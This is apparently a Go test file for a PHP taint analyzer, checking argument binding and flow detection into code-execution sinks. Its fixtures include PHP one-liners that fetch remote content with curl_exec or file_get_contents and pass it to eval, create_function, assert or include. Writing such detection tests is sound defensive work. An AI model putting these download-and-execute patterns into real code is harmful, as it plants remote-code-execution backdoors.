package phptaint

import (
	"context"
	"testing"

	"github.com/VKCOM/php-parser/pkg/ast"
)

func TestBoundArg(t *testing.T) {
	for _, test := range []struct {
		name, call string
		index      int
		param      string
		want       string
		certain    bool
	}{
		{"positional", "f('a', 'b')", 1, "second", "'b'", true},
		{"named", "f(second: 'b')", 1, "second", "'b'", true},
		{"reordered", "f(second: 'b', first: 'a')", 0, "first", "'a'", true},
		{"named after positional", "f('a', second: 'b')", 1, "second", "'b'", true},
		{"wrong case", "f(Second: 'b')", 1, "second", "", false},
		{"named argument in the position of another", "f(second: 'b')", 0, "first", "", false},
		{"missing", "f('a')", 1, "second", "", false},
		{"spread before", "f(...'s')", 1, "second", "'s'", false},
		{"several spreads", "f('a', ...'s', ...'t')", 1, "second", "'s''t'", false},
		{"spread after", "f('a', ...'s')", 0, "first", "'a'", true},
		{"named after spread", "f(...'s', second: 'b')", 1, "second", "'b'", true},
	} {
		t.Run(test.name, func(t *testing.T) {
			exprs, certain := boundArg(firstCall(t, "<?php "+test.call+";").Args, test.index, test.param)
			got := ""
			for _, expr := range exprs {
				got += string(expr.(*ast.ScalarString).Value)
			}
			if got != test.want || certain != test.certain {
				t.Errorf("got %q certain=%t, want %q certain=%t", got, certain, test.want, test.certain)
			}
		})
	}
}

// analyzedFlow runs the public entry point and requires exactly one flow.
func analyzedFlow(t *testing.T, src string) Result {
	t.Helper()
	report := Analyze(context.Background(), []byte(src))
	if report.Status != StatusAnalyzed || len(report.Results) != 1 {
		t.Fatalf("status=%v reason=%q results=%+v, want one flow\n%s", report.Status, report.Reason, report.Results, src)
	}
	return report.Results[0]
}

func TestNamedArgumentsReachModeledCalls(t *testing.T) {
	for _, test := range []struct {
		src  string
		conf Confidence
	}{
		{"<?php eval(file_get_contents(use_include_path: false, filename: 'http://example.invalid/x'));", ConfidenceHigh},
		{"<?php eval(base64_decode(strict: true, string: curl_exec($c)));", ConfidenceCertain},
		{"<?php eval(base64_decode(strict: curl_exec($c), string: 'eA=='));", ConfidenceHigh},
		{"<?php eval(pack(...curl_exec($c)));", ConfidenceCertain},
		{"<?php file_put_contents(data: curl_exec($c), filename: $f); include $f;", ConfidenceHigh},
		{"<?php create_function(code: curl_exec($c), args: '');", ConfidenceHigh},
		{"<?php assert(description: 'x', assertion: curl_exec($c));", ConfidenceHigh},
	} {
		if got := analyzedFlow(t, test.src); got.Confidence != test.conf {
			t.Errorf("%s: confidence = %v, want %v", test.src, got.Confidence, test.conf)
		}
	}
	// Any spread can supply the argument, so none may be passed over.
	for _, src := range []string{
		"<?php create_function(...[''], ...[curl_exec($c)]);",
		"<?php create_function(...['', curl_exec($c)]);",
		"<?php assert(...[], ...[curl_exec($c)]);",
		"<?php file_put_contents($f, ...[], ...[curl_exec($c)]); include $f;",
		"<?php eval(base64_decode(...[], ...[curl_exec($c)]));",
	} {
		analyzedFlow(t, src)
	}
	report := Analyze(context.Background(), []byte("<?php assert(description: curl_exec($c), assertion: $ok);"))
	if report.Status != StatusAnalyzed || len(report.Results) != 0 {
		t.Errorf("assert description was treated as executed: %+v", report)
	}
}
